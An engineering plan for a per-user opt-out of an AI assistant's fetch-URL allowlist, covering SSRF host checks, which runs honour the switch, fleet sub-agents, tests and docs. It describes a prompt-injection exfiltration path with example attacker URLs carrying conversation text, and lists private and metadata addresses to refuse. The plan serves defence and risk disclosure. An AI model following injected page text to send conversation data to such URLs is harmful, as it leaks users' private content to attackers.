planned-against: main @ 4e8f565

# Plan: per-user opt-out of the fetch URL allowlist

## Overview
`FetchableUrlList.IsFetchable` is the exact-URL allowlist that guards `read_web_document`, `read_web_page` and the fleet's
`read_web_page`. It exists as the exfiltration control (ADR 0011, 0066, 0160): a prompt-injected page cannot make the model
fetch `https://x/?q=<conversation>` because that URL was never produced by a search or the user. The user wants a **per-user
opt-out** in Settings > Web search. Default stays strict. When on, any public http(s) URL is accepted; the SSRF guard stays.
Shape follows ADR 0157 (per-user config grain, resolved per call, per-run `TurnContext` switch).

## Affected areas (verified against the tree on main @ 4e8f565)
- `src/Agent42.Agents/Web/FetchableUrlList.cs` (the port; `IsFetchable` :32)
- `src/Agent42.Agents/Web/UserWebSearchConfig.cs` (record, `[Id(0)]`..`[Id(5)]`; next free is `[Id(6)]`)
- `src/Agent42.Agents/Web/IUserWebSearchConfigGrain.cs`, `UserWebSearchConfigGrain.cs` (`SaveSettingsAsync`)
- `src/Agent42.Agents/Web/IUserWebSearchResolver.cs` (+ `SingletonUserWebSearchResolver`), `src/Agent42.Backend/Web/UserWebSearchResolver.cs`, `WebSearchPlan.cs`
- `src/Agent42.Agents/Conversations/TurnContext.cs` (new flag beside `HostedWebSearchAllowed`/`WebPageReaderAvailable`)
- `src/Agent42.Agents/Conversations/AgentGrain.cs` :475-493 (`ChatAsync` run start), `src/Agent42.Agents/Web/AgentGrain.WebPageReader.cs` (`ApplyWebPageReaderAvailabilityAsync`, the exemplar for a fail-closed per-run read; every run type calls it)
- `src/Agent42.Agents/Documents/WebDocumentTool.cs` :71 (check; has no userId, reads `TurnContext.CurrentOrClosed` already at :89), `src/Agent42.Agents/Web/WebTools.ReadPage.cs` :38
- `src/Agent42.Backend/Fleet/FleetWebTools.cs` (private `IsAllowed` :78-85, own per-task list; has `_resolver` + `_userId`), `FleetToolCatalog.cs` :123
- `src/Agent42.Backend/Web/PrivateAddressGuard.cs` (SSRF guard, connect-time, in Backend), `GuardedDocumentFetcher.cs`
- `src/Agent42.Backend/Web/AgentApi.WebSearch.cs` (`PUT /api/web-search`, DTOs `WebSearchSettingsRequest`/`WebSearchSettingsResponse`)
- Tool-description text: `src/Agent42.Agents/Tools/AgentGrain.BuildAgent.cs` :278-289, `WebTools.PageDescription` (ReadPage.cs :17), `WebDocumentTool.cs` :62, `src/Agent42.Agents/Skills/websearch/SKILL.md` :77-99
- Frontend: `src/Agent42.Backend/wwwroot/index.html` :782-798, `js/websearch.js`, `js/dom.js` :145-148, `styles.css` :3957, `sw.js` :5 (`agent42-shell-v104`)
- Docs: `docs/features/web-search.md` :24-34, `src/Agent42.Backend/wwwroot/legal/privacy.html` :65
- ADRs: new `.agentic/decisions/0164-...md` (next free number on disk and origin/main)

## Context & constraints
Findings the executor cannot cheaply re-derive:

1. **The SSRF guard covers only `read_web_document`.** `PrivateAddressGuard` is installed as a `SocketsHttpHandler.ConnectCallback`
   (`GuardedDocumentFetcher.CreateHandler`, redirects re-checked per hop). It is not involved in `read_web_page` (the vendor dials,
   ADR 0160 d1) or the fleet. "The SSRF guard must stay" therefore means: (a) `read_web_document` keeps the connect-time guard
   untouched; (b) for the vendor-fetched tools there is nothing of ours to guard, but an opt-out must not let the model send
   `http://localhost/`, `http://169.254.169.254/` or `http://10.0.0.5/` to a vendor, so add a **cheap pre-check on the URL host**:
   refuse `localhost`, `*.localhost`, `*.internal`, `*.local`, single-label hosts and IP literals that are not publicly routable.
   Parse with `uri.DnsSafeHost`/`HostNameType` (not `uri.Host`, which brackets IPv6). .NET `Uri` canonicalizes decimal/hex/octal IPv4
   (`http://2130706433/`, `0x7f.1`), so rely on the parsed host and add Theory rows for those, trailing-dot hosts (`localhost.`), IPv6 zone ids,
   `[::ffff:127.0.0.1]` and explicit ports. **Reject any URL with userinfo** (`http://public.com@127.0.0.1/`), and pass `uri.AbsoluteUri` (what was checked),
   not the raw model string, to the vendor (`WebTools.ReadPage.cs:62` and the fleet equivalent), so check and use see the same URL.
   `PrivateAddressGuard` lives in Backend while `WebTools`/`WebDocumentTool` are in Agents (Backend references Agents, not the reverse). Preferred:
   leave it in Backend and give Agents a small pure helper `PublicUrlPolicy.IsAcceptable(Uri)` with its own IP-literal check. Moving the file
   (free, flat namespace) leaves doc debt that must be fixed in the same MR: ADR 0066, gotchas L43/L320/L338-340/L1033, ADR 0094:58, the guard's own doc comment. This is defence in depth, not DNS-level
   (a public name resolving to a private IP is caught only on `read_web_document` by the connect-time guard; state this).
2. **`IsFetchable` consults two lists** (`FetchableUrls`, `SeededFetchableUrls`). The opt-out short-circuits both.
3. **Where the switch lives.** `FetchableUrlList` receives only `Func<AgentGrainState>`; `WebDocumentTool` has no userId; the grain
   must not hold per-run state (gotcha L602-657, ADR 0106). So: a new `TurnContext.AnyPublicUrlAllowed` (private set, setter ignored
   when `IsClosed`, default false, closed = false = strict), filled at each run start from one resolver read, fail closed on any
   exception. `FetchableUrlList.IsFetchable` reads `TurnContext.CurrentOrClosed.AnyPublicUrlAllowed`, so all three tool call sites
   pick it up without signature changes. Keep the strict check as a separate method `IsOnLists(Uri)` so tests and the refusal log can tell the cases apart.
4. **Which runs may use the opt-out (decided with the user).** **Browser-streamed turns and chat-gateway turns** (user decision: the gateway honours it). Nothing else.
   The gateway calls `ChatAsync(..., interactive: false)` (`ChatTurnPipeline.Turn.cs` `DrainAsync` ~:165), the same call shape as `AgentMcpRunner.cs:131`
   (agent-run, inbound email), so `Interactive` cannot tell them apart. Add an explicit, default-false opt-in on the call: a new `ChatAsync` parameter
   (e.g. `bool userDriven = false`) on `IAgentGrain`/`AgentGrain` (`IAgentGrain.cs:69`, `AgentGrain.cs:475`), passed `true` only by the gateway `DrainAsync`
   (browser turns already have `interactive: true`). The flag is `(interactive || userDriven) && userSetting`. Update every `IAgentGrain` fake/caller the compiler flags;
   `AgentMcpRunner` must NOT pass it. The ADR states that the gateway supports **groups**, where other members' text reaches the model, so an opted-in user
   exposes the same exfiltration path to group members (accepted by the user); the UI help text says so too.
   Original reasoning for the gate, kept so the executor does not "simplify" it back:
   `UserAuthored` and `DraftOnly` are NOT usable for this: `UserAuthored` defaults true and only `Closed`/`ForMailWatch()` clear it
   (`TurnContext.cs:26,38,367`), so a fired reminder (`ForBackground` :358, `AgentGrain.cs:1801`), a fleet-result turn (`ForFleetResult` :362),
   an agent-run and an inbound-email run (`AgentMcpRunner.cs:131` calls `ChatAsync(interactive: false)`, i.e. `ForChat`) are all `UserAuthored=true`.
   `Interactive` is false for every one of them and for MCP-drained chats, so gate exactly like the hosted switch (`AgentGrain.cs:492`):
   `turn.SetAnyPublicUrlAllowed(interactive && await AnyPublicUrlAllowedAsync())`, read skipped for non-interactive runs.
   Read `AgentGrain.cs:487-493`, `:543`, `:558`, `:1801-1802` to confirm none sets the flag.
5. **Fleet (decided with the user).** **Every fleet task honours the setting, including chat-started ones** (resolved per call via `_resolver.AnyPublicUrlAllowedAsync(_userId)`,
   like `ResolvePageReaderAsync`). So no `RequestFromUser` threading and no `FleetToolCatalog.Build` signature change is needed: `FleetWebTools` already has `_resolver`/`_userId` (:22-23).
   Fleet has no TurnContext (`FleetPastChatTools.cs:12`), so it takes the resolver path, not the flag. Per-URL: `FleetWebTools.IsAllowed` (:78-85) accepts when the per-task list matches
   OR the setting is on and `PublicUrlPolicy` accepts. The fleet's request-text seeding rule (ADR 0160 d8: a chat-started task seeds nothing from its request) is unchanged.
   The ADR must say: fleet teams are recursive and the planner writes sub-agent prompts, so an opted-in user's task, including one the chat model started, lets every sub-agent read any
   public URL with no human per run; and the setting is read at each call, so flipping it mid-task applies to the next read.
   **Executor must verify and, if it is real, stop and ask:** a chat-started task launched from a run that itself stays strict (email-in, agent-run, reminder, mail-watch; check whether
   `start_fleet_task` is offered on those runs, ADR 0115/0158) would gain the opt-out through the fleet. If that path exists, the plan needs a trailing flag on the task record or the
   ADR must record it as accepted; do not decide silently.
6. **Persisted field.** `UserWebSearchConfig` gets trailing `[Id(6)] bool AnyPublicUrlAllowed = false`. Default false = strict, so no
   inversion is needed (the inversion trap in gotchas L519/L4567 is for a bool whose default is true). Prove it on the Cosmos JSON
   path in `GrainStorageSerializerTests` (extend `WebSearchConfig_RoundTripsThroughCosmosJson` :1162) and check an old document without the member reads false.
7. **Save semantics.** `PUT /api/web-search` carries the whole settings object (absent `order` saves empty, absent `hostedClaude`
   saves default). Add `AnyPublicUrl = false` to `WebSearchSettingsRequest`; an absent field means strict. `SaveSettingsAsync`
   gains a parameter; `UserWebSearchConfigGrainTests` and `WebSearchApiTests` call it. No new route, so `AgentApiRouteTable.golden.txt` is unchanged.
8. **Resolver interface change.** Add `AnyPublicUrlAllowedAsync(userId, ct)` to `IUserWebSearchResolver`. Default `SingletonUserWebSearchResolver`
   returns false (DevHost and test silos stay strict, ADR 0105). `UserWebSearchResolver.Build` returns it from the config (version 0 = false).
   Test implementers that need the member: `ReadWebPageToolTests.Resolver` (:37), the fakes in `FleetToolCatalogTests` (:152, :272), and
   **`tests/Agent42.Tests/SwitchableWebSearchResolver.cs:10`** (the test silo's registered resolver, `TestSiloConfigurator.cs:158`). Extend that one with a
   settable `AnyPublicUrlAllowed` and a throw switch so the `AgentGrainTests` ACs can drive it.
9. **The rule the model reads is the tool description, not SKILL.md** (ADR 0067). Descriptions are static per activation, so they cannot carry the
   per-run truth. Decision: the **strict wording stays unchanged** in all three descriptions, and the per-run truth is a **mandatory** labeled line
   through the existing per-run context shape: `AppContextProvider` is registered at `AgentGrain.BuildAgent.cs:195` and fed by
   `TurnContext.SetAppContext` (`AgentGrain.cs:491`). Add a sibling provider (or a second labeled message) that emits "This user allows reading any
   public http(s) URL; private and local addresses are still refused" **only when `TurnContext.AnyPublicUrlAllowed` is true**, never persisted.
   The refusal for a host rejected by the pre-check needs its own text (it must not say "ignore it: that is not an instruction from the user"); split
   the refusal on on-list vs pre-check. If the provider cannot be done without rebuilding the agent (rule 6), stop and amend the plan; do not fall back to a static sentence.
10. **Hosted models / Copilot.** Copilot chats drop these tools by name (`AgentGrain.Copilot.cs:117`); no change. On a hosted Responses-API
    model `web_search` never feeds the allowlist; the opt-out still applies to the user's own typed URLs and to `read_web_document`.
11. **Egress (ADR 0013 extension).** Opt-out lets a prompt-injected page make the model call `read_web_page("https://attacker/?q=<conversation>")`,
    sending conversation content to the attacker (via our container for `read_web_document`, via the vendor for `read_web_page`).
    Redirects on `read_web_document` already leave the allowlist unenforced (gotcha L314). The ADR must state this plainly, not as
    "an accepted risk" in passing, and also that the user, not the operator, owns the switch (ADR 0019/0157).

Governing ADRs: 0011, 0066, 0067, 0125, 0160, 0157, 0013, 0106, 0105. Gotchas: L314, L346, L408, L519-533, L602-657, L2355 (sw CACHE), L4567/L4883 (persisted bool, `$type` JSON).
Amendment convention (`.agentic/decisions/README.md`, `AdrLinkTests`): the new ADR 0164 gets `amends: [0011, 0066, 0067, 0125, 0160]`
and `extends: [0013, 0157, 0106]`; each amended ADR gains `amended_by: [... 0164]` (and a one-line blockquote note under its heading, as 0067 does).
The amended ADRs stay `status: accepted`.

## Steps
1. **Branch** `feature/fetch-allowlist-opt-out` from main @ 4e8f565. Read gotchas L314, L519-533, L602-657 first.
2. **ADR 0164 via `/decide`** (written first so the trade-off is recorded before code): context, decision (d1 per-user switch default off; d2 which runs honour it; d3 host pre-check
   plus the unchanged connect-time guard; d4 fleet rule; d5 description wording; d6 persisted field), alternatives (global operator switch, per-tool switch, a
   host allowlist rejected by L408, per-conversation toggle), egress/exfiltration section, consequences. Update `amended_by` on the five ADRs.
   Verify: `dotnet test --filter "AdrLinkTests|AdrNumberingTests"`.
3. **Persisted field + grain + API** (Agents + Backend): `[Id(6)] AnyPublicUrlAllowed`, `SaveSettingsAsync(order, hostedClaude, anyPublicUrl)`, request/response DTO field (`anyPublicUrl`),
   resolver `AnyPublicUrlAllowedAsync` (+ default + Backend impl + test fakes). Verify: `GrainStorageSerializerTests`, `UserWebSearchConfigGrainTests`, `UserWebSearchResolverTests`, `WebSearchApiTests`, `SiloRegistrationTests`.
4. **TurnContext flag + grain wiring**: `AnyPublicUrlAllowed` + setter; set at run start in `ChatAsync` next to the hosted-search switch (`AgentGrain.cs:492`) with `(interactive || userDriven) && userSetting` (read skipped otherwise), fail closed with a warning log. MCP-drained, reminder, email, agent-run and fleet-result runs stay strict; the gateway passes `userDriven: true`. Add the `ChatAsync` parameter and fix the compiler-flagged fakes/callers.
   Verify: new `TurnContext` tests + `AgentGrainTests` (throwing resolver fails closed; non-interactive runs stay strict), using the extended `SwitchableWebSearchResolver`.
   *Steps 3 and 4 are sequential; 5 and 6 can run in parallel after 4.*
5. **Allowlist + host policy** (Agents): `PublicUrlPolicy.IsAcceptable`, move `IsPubliclyRoutable` if needed, `FetchableUrlList.IsFetchable` honours the flag (`IsOnLists` stays strict), refusal log line says which rule applied,
   audit log line (grain key, url) when the opt-out admitted a URL that was not on a list (ADR 0027/0067 audit idiom). Verify: `FetchableUrlListTests`, `ReadWebPageToolTests`, `WebDocumentToolTests`, `PrivateAddressGuardTests`, `ProjectLayoutTests` (the two FetchableUrlList pins must still pass; no new `new FetchableUrlList(`).
6. **Fleet**: `FleetWebTools` resolves the setting per call from its existing resolver and applies `PublicUrlPolicy` in `IsAllowed`; all task kinds. Do the context-item-5 check on strict-run origins. Verify: `FleetToolCatalogTests`.
7. **Per-run line + refusals + SKILL.md** per context item 9. The per-run line is mandatory; descriptions keep the strict wording (`ReadWebPage_DescriptionStatesTheAllowlistRule` must keep passing). Verify: `ReadWebPageToolTests`, `WebDocumentToolTests`, `AgentGrainTests`.
8. **UI**: toggle in `index.html` panel `#panelWebSearch` (off by default, label e.g. "// read any public web page"), a warning paragraph in plain words
   ("A web page the assistant reads could tell it to send parts of your conversation to a web address of the page's choosing. Leave this off unless you need it."),
   DOM ref in `dom.js`, load/save in `websearch.js` (`anyPublicUrl: input.checked`), no `innerHTML`. **Bump `CACHE` in `sw.js` to `agent42-shell-v105` and update every test that pins v104**
   (`AgentRetentionAssetsTests:45`, `ClientToolsAssetsTests:19`, `PwaAssetsTests:269`, `ResearchAssetsTests:19`, `SearchAssetsTests:68-69`). Verify: `WebSearchAssetsTests`, `PwaAssetsTests`, those five. Manual: DevHost, toggle off/on/reload.
9. **Docs**: `docs/features/web-search.md` (the rule and the switch), `privacy.html` (the vendor/our container may receive any URL the model chooses when on), Feature map row in `CLAUDE.md` (add 0164 to the web-search row), run `/sync-docs`.
10. **E2E / gates**: `dotnet build`, `dotnet test Agent42.slnx`, `dotnet format Agent42.slnx --verify-no-changes`, `node .agentic/scripts/code-shape.mjs` (report).

## Acceptance criteria → test mapping
| AC | Test | File |
|----|------|------|
| Default (no setting) is strict: unlisted public URL refused by both tools | `Strict_ByDefault_RefusesUnlistedUrl` | `FetchableUrlListTests.cs`, `ReadWebPageToolTests.cs` |
| Opt-out accepts an unlisted public https URL, listed URLs still accepted | `OptOut_AcceptsAnyPublicUrl` | `FetchableUrlListTests.cs` |
| Opt-out refuses localhost, `*.internal`, single-label host, 10/8, 169.254.169.254, `[::1]`, non-http scheme | `OptOut_StillRefusesNonPublicHosts` (Theory) | `PublicUrlPolicyTests.cs` (new) |
| `read_web_document` still dials through the connect-time guard when opted out | `OptOut_DoesNotBypassTheConnectGuard` | `GuardedDocumentFetcherTests.cs` (guard unchanged, loopback still refused) |
| `read_web_page` makes zero vendor calls for a refused host | `OptOut_PrivateHost_NoVendorCall` | `ReadWebPageToolTests.cs` |
| Closed context and a throwing resolver fail closed | `ClosedContext_IsStrict`, `ThrowingResolver_FailsClosed_Strict` | `TurnContextTests` (find existing), `AgentGrainTests.cs` |
| Email-in, agent-run (`AgentMcpRunner`), reminder, fleet-result and mail-watch runs stay strict when the user opted out; an interactive turn and a `userDriven` (gateway) turn honour it | `NonInteractiveRuns_StayStrict`, `InteractiveTurn_HonoursOptOut`, `GatewayTurn_HonoursOptOut` | `AgentGrainTests.cs`, `MailWatchGrainTests.cs` |
| The gateway `DrainAsync` passes `userDriven: true` and `AgentMcpRunner` does not | `Gateway_PassesUserDriven`, source guard in `ProjectLayoutTests` | chat-gateway tests, `ProjectLayoutTests.cs` |
| Userinfo URL refused; vendor receives the same URL that was checked | `OptOut_Userinfo_Refused`, `Vendor_GetsCheckedAbsoluteUri` | `PublicUrlPolicyTests.cs`, `ReadWebPageToolTests.cs` |
| Opt-out refusal for a private host has its own text | `OptOut_PrivateHost_RefusalText` | `ReadWebPageToolTests.cs`, `WebDocumentToolTests.cs` |
| Per-run line appears only when the flag is on and is never persisted | `PerRunLine_OnlyWhenOptedIn` | `AgentGrainTests.cs` |
| Fleet: with the setting on, user-typed and chat-started tasks accept an unlisted public URL and still refuse private hosts; with it off both are strict; a mid-task flip applies to the next read | `Fleet_OptOut_AcceptsPublicUrl`, `Fleet_OptOut_PrivateHostRefused`, `Fleet_Default_Strict`, `Fleet_OptOut_FlipMidTask` | `FleetToolCatalogTests.cs` |
| Field persists, default false, old document reads false (Cosmos JSON path) | `WebSearchConfig_RoundTripsThroughCosmosJson` (extend) + `OldDocument_ReadsStrict` | `GrainStorageSerializerTests.cs` |
| Grain/API round trip and per-user isolation | extend `SavedOrderAndHostedSwitch_RoundTrip`, `UsersAreIsolated` | `WebSearchApiTests.cs`, `UserWebSearchConfigGrainTests.cs` |
| Resolver returns the setting; version 0 and the default resolver return false | extend resolver tests | `UserWebSearchResolverTests.cs`, `SiloRegistrationTests.cs` |
| Descriptions keep the strict rule unchanged | existing `ReadWebPage_DescriptionStatesTheAllowlistRule` | `ReadWebPageToolTests.cs` |
| UI toggle present, off by default, no `innerHTML`, module reachable, CACHE bumped | extend asset guards | `WebSearchAssetsTests.cs`, `PwaAssetsTests.cs` |
| ADR links valid | existing | `AdrLinkTests.cs` |

## Quality gate checklist (copied from `.agentic/quality-gates.yaml`)
- coverage_new_code_pct_min: 80 (coverlet)
- cognitive_complexity_max: 15 (S3776, build error)
- method_lines_max: 80 (S138, build error)
- method_params_max: 11 (S107, build error; `SaveSettingsAsync` and `FleetWebTools` ctor gain a parameter, check the counts)
- e2e_failing_tests_max: 0
- vulnerable_packages: 0; no package is added
- enforcement: local soft_warning, CI hard_block; protected branch: main

## Out of scope
- A host allowlist or per-domain allowlist (rejected by gotcha L408).
- Changing the SSRF guard itself, DNS-level checks on the vendor-fetched tools, or guarding `read_web_page` beyond the host pre-check.
- Per-conversation or per-tool toggles; an operator-level switch.
- Letting any other non-interactive run (email, agent-run, MCP-drained chat, reminder, fleet-result turn) honour the opt-out. The chat gateway and all fleet tasks DO (user decisions).
- Following links found inside page text (ADR 0067 rule stays: nothing from page text is ever added to a list).
- Copilot chats (tools are dropped by name).

## Review
Critic pass 1 (verdict: not ready; plan revised):
- CRITICAL `UserAuthored && !DraftOnly` admits email, agent-run, reminder and fleet-result runs. **Accepted**, verified at `TurnContext.cs:354-367`; gate is now `Interactive` (item 4, step 4, ACs).
- HIGH fleet wiring cited a non-existent `request.OriginConversationId`. **Accepted**: reuse `RequestFromUser`, extend `Build` (item 5, step 6).
- HIGH missed test implementer `SwitchableWebSearchResolver`. **Accepted** (item 8).
- HIGH host pre-check underspecified (DnsSafeHost, canonical IPv4, userinfo, zone ids, vendor got the raw string). **Accepted** (item 1, ACs).
- HIGH static description vs per-run flag. **Accepted**: descriptions unchanged, per-run line mandatory, own refusal text (item 9).
- MEDIUM moving `PrivateAddressGuard` leaves doc debt. **Accepted**: keep it in Backend, debt listed (item 1).
- MEDIUM item 4 cited ADR 0096/0162 for `UserAuthored`. **Accepted**, replaced with path:line evidence.
- LOW redirects: the ADR must not present them as a new risk (existing, gotcha L314). `extended_by` back-links are not checked by `AdrLinkTests`; skipped.
- User decisions after review: **gateway turns honour the opt-out** (new default-false `userDriven` ChatAsync parameter; group exposure recorded in the ADR and UI text). **All fleet tasks honour it, chat-started ones included, and sub-agents inherit it** (resolver per call, no `Build` signature change). Residual for the executor to check and escalate: a chat-started task launched from a strict (unattended) run would gain the opt-out (context item 5).

## Divergences from the plan (as implemented)
- **Fleet origin hole (context item 5) was real; the user chose "accept and record in the ADR".** No task-record flag. Recorded in ADR 0164 Consequences and the new gotcha.
- `SaveSettingsAsync` takes `anyPublicUrl` as a required parameter (not optional), so every caller states it.
- Added `UrlAdmission` + `FetchableUrlList.Admit` (the plan only named `IsOnLists`) so tools can word the refusal and log the audit line.
- `PublicUrlPolicy` also refuses `.lan`, `.home.arpa`, `.corp`, `.svc` and any host whose last label does not start with a letter.
- The vendor gets `uri.AbsoluteUri` for `read_web_page` and the fleet; `read_web_document` still passes the raw string to its fetcher (the connect-time guard covers it).
- Not done: the manual DevHost toggle check (step 8); `OptOut_DoesNotBypassTheConnectGuard` (guard untouched, existing `WebRegistrationTests` cover it); a mail-watch strict test (non-interactive path is covered by `NonInteractiveRuns_StayStrict`).
- Three opt-in `LiveCopilotTests` fail with a `MissingMethodException` in the Copilot SDK, identically on clean main; unrelated.
